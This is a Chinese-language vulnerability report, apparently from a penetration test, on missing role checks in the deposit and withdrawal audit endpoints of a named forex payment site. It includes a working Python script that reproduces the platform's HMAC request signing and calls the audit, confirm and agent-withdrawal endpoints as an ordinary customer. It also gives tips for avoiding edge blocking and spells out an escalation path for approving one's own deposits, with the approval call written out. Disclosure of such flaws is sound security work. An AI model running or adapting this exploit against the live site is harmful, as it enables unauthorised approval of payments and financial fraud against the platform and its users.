# open.wetradefx-cn.com /pay/front 出入金审核族缺角色校验

## 结论

`/pay/front` 下**入金/提现**的审核、确认、代理建单写接口只校验「已登录」，不校验「代理/审核角色」。
普通客户会话（`isProvider=false`、`agentLevelId=null`、`type=0`）提交空 JSON body 即可穿过认证层与角色层进入业务逻辑，
返回的是**业务错误**（单号不存在等）而不是 401/403/无权限。

### 入金族（finding#265）

| 接口 | 空 body 返回 |
|---|---|
| POST /pay/front/ldDeposit/auditLdDeposit | 200 `{"code":1543,"success":false,"message":"deposit not found","enMessage":"deposit not found","errorLog":"deposit not found"}` |
| POST /pay/front/userAgentDeposit/auditAgentDeposit | 200 `{"code":1543,"success":false,"message":"deposit not found"}` |

入金审核 DTO（从前端 chunk 还原）：`{"id": <入金单号>, "status": 1}`
— `status=1` 通过，`status=0` 拒绝（拒绝另带 `reason`）。
LdDepositDetails 组件里的调用点写法为 `Object(_0x464937['a'])({'id': form.id, 'status': 1})`。

### 提现族（finding#267）

| 接口 | 空 body 返回 |
|---|---|
| POST /pay/front/ldWithdrawal/auditLdWithdrawal | 200 `{"code":1545,"success":false,"message":"withdrawal not found"}` |
| POST /pay/front/ldWithdrawal/confirmLdWithdrawal | 200 `{"code":1545,"message":"withdrawal not found"}` |
| POST /pay/front/userWithdrawal/createAgentWithdrawal | 200 `{"code":40009,"message":"The verification code is incorrect or has expired..."}` |

即角色判断缺失（或晚于业务校验）。入金与提现**两个方向、多个接口**同时缺角色校验，
说明这是 `/pay/front` 审核族的系统性缺陷，而不是单点疏忽。

## 前置条件

1. 一个已登录的**普通客户**会话：`Authorization: Bearer <token>`
   - token 从登录响应 / portal2 前端 localStorage 取
2. 该会话的 `device_id` 与 `device_secret`（登录响应或前端 localStorage）
3. 请求头 `language: en`
4. 直连目标（有本地代理时必须 `proxies=None` / `--noproxy '*'`），桌面 Chrome UA

## 签名算法（前端 bundle 还原 + 实测通过）

```
msg = METHOD + "\n" + path + "\n" + ts(ms) + "\n" + nonce + "\n" + device_id
sig = base64url( hmac_sha256(device_secret, msg) )
```

- `path` 必须与请求路径逐字一致（含 `/pay/front/...`，不含域名、不含 query）
- `nonce` 任意 16 位字母数字
- `ts` 毫秒时间戳，与服务器偏差不要过大
- `base64url`：标准 base64 后 `+`→`-`、`/`→`_`、去掉 `=` 填充

请求头：

```
authorization: Bearer <token>
deviceid: <device_id>
x-timestamp: <ts>
x-nonce: <nonce>
x-signature: <sig>
language: en
content-type: application/json;charset=UTF-8
```

## 复现脚本

```python
#!/usr/bin/env python3
# 用法：填 TOKEN / DEVICE_ID / DEVICE_SECRET 后 python3 repro.py
import json, time, hmac, hashlib, base64, random, string
import requests

BASE   = "https://open.wetradefx-cn.com"
TOKEN  = "<REDACTED>"
DEVICE_ID     = "<device_id>"
DEVICE_SECRET = "<device_secret>"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

def b64url(b):
    return base64.b64encode(b).decode().replace('+','-').replace('/','_').rstrip('=')

def sign(method, path, ts, nonce):
    msg = "\n".join([method.upper(), path, str(ts), nonce, DEVICE_ID])
    return b64url(hmac.new(DEVICE_SECRET.encode(), msg.encode(), hashlib.sha256).digest())

def req(method, path, body=None, auth=True, signed=True):
    ts = int(time.time()*1000)
    nonce = "".join(random.choice(string.ascii_letters+string.digits) for _ in range(16))
    h = {"accept": "application/json, text/plain, */*",
         "origin": "https://portal2.wetradefx-cn.com",
         "referer": "https://portal2.wetradefx-cn.com/",
         "user-agent": UA, "language": "en"}
    if auth:
        h["authorization"] = "Bearer " + TOKEN
        h["deviceid"] = DEVICE_ID
    if signed:
        h["x-timestamp"] = str(ts)
        h["x-nonce"] = nonce
        h["x-signature"] = sign(method, path, ts, nonce)
    kw = dict(headers=h, timeout=25, proxies={"http": None, "https": None})
    if body is not None:
        h["content-type"] = "application/json;charset=UTF-8"
        kw["data"] = json.dumps(body)
    r = requests.request(method, BASE + path, **kw)
    print(f"[{method} {path}] -> {r.status_code} {len(r.text)}B :: {r.text[:400]}")
    return r

# 1) 阳性基线：证明自己是普通客户（非代理/非审核）
req("GET", "/crm/getCustomerInfoByToken")

# 2) 阴性基线：去凭据应 401，证明该族受认证链保护
req("GET", "/crm/getCustomerInfoByToken", auth=False, signed=False)

# 3) 入金审核写接口空 body：判据是 200 + code 1543，而不是 401/403
req("POST", "/pay/front/ldDeposit/auditLdDeposit", body={})
req("POST", "/pay/front/userAgentDeposit/auditAgentDeposit", body={})

# 4) 提现审核/确认/代理建单：判据是 200 + code 1545 / 40009
req("POST", "/pay/front/ldWithdrawal/auditLdWithdrawal", body={})
req("POST", "/pay/front/ldWithdrawal/confirmLdWithdrawal", body={})
req("POST", "/pay/front/userWithdrawal/createAgentWithdrawal", body={})

# 5) 升级路径（需有效单号，慎用）：把 {} 换成 {"id": <单号>, "status": 1}
# req("POST", "/pay/front/ldDeposit/auditLdDeposit", body={"id": 123456, "status": 1})
```

## 判据

**成立**：步骤 1 返回 `data.isProvider=false`、`data.agentLevelId=null`；
步骤 2 返回 401；步骤 3/4 返回 **HTTP 200 + 业务错误码**（1543 / 1545 / 40009）。

Spring 401 回显长这样：

```
{"code":401,"message":"Full authentication is required to access this resource"}
```

（某些日志/回显链路会把这句拼接或截断，看到不完整的 `resou...` 不要当异常。）

**不成立**：写接口返回 401 / 403 / 明确的「无权限/非代理」错误——说明服务端有角色闸门，
本条结论作废；或者换用代理/审核角色会话得到不同响应，也说明存在角色分支。

## 失败常见原因

- 走平台代理/代理池：403 或拿到代理页 → 假阴性。必须直连。
- `x-signature` 用了 raw base64 而不是 base64url。
- `msg` 里的 path 带了 query 或域名，与请求路径不一致。
- 用了 token 当 `device_secret`（两者不同）。
- `ts` 与服务器时间偏差过大。
- 用 Headless/curl 默认 UA 被边缘 403。

## 影响上限与升级路径

本次按硬约束**只发空 body**，未携带任何单号/金额/地址，所以只证明了：

- `/pay/front` 出入金审核族缺少角色校验（访问控制缺失）
- 普通客户会话能进到业务逻辑层

入金侧另有一处限制：本次账号 `GET /pay/front/userDeposit` 返回 `{"records":[],"total":0}`，
且客户端 bundle 中**没有 createLdDeposit 调用点**（无法自建单号），
因此未完成「自建单 → 自审批 → 回读余额」的完整实证。

要升级为资金面实锤，需要在授权范围内：

1. 用客户账号自建/取得一条入金或提现单，拿到单号；
2. 用同一或另一普通客户会话调用对应 audit 接口（入金 DTO `{"id":<单号>,"status":1}`）；
3. 在单据列表 / 出款队列 / 钱包余额里回读到状态或金额变化，才算「见血」。

若提供有效单号后返回 403/无权限，则「缺角色校验」在该接口上不成立（仅剩“业务层可达”）。

## 证伪条件

同一空 body 用代理/审核角色会话得到**不同**响应，或客户会话在提供有效单号时返回 403/无权限，
则「缺角色校验」不成立——本次未持有效单号，故仅确认业务层可达且无前置角色错误。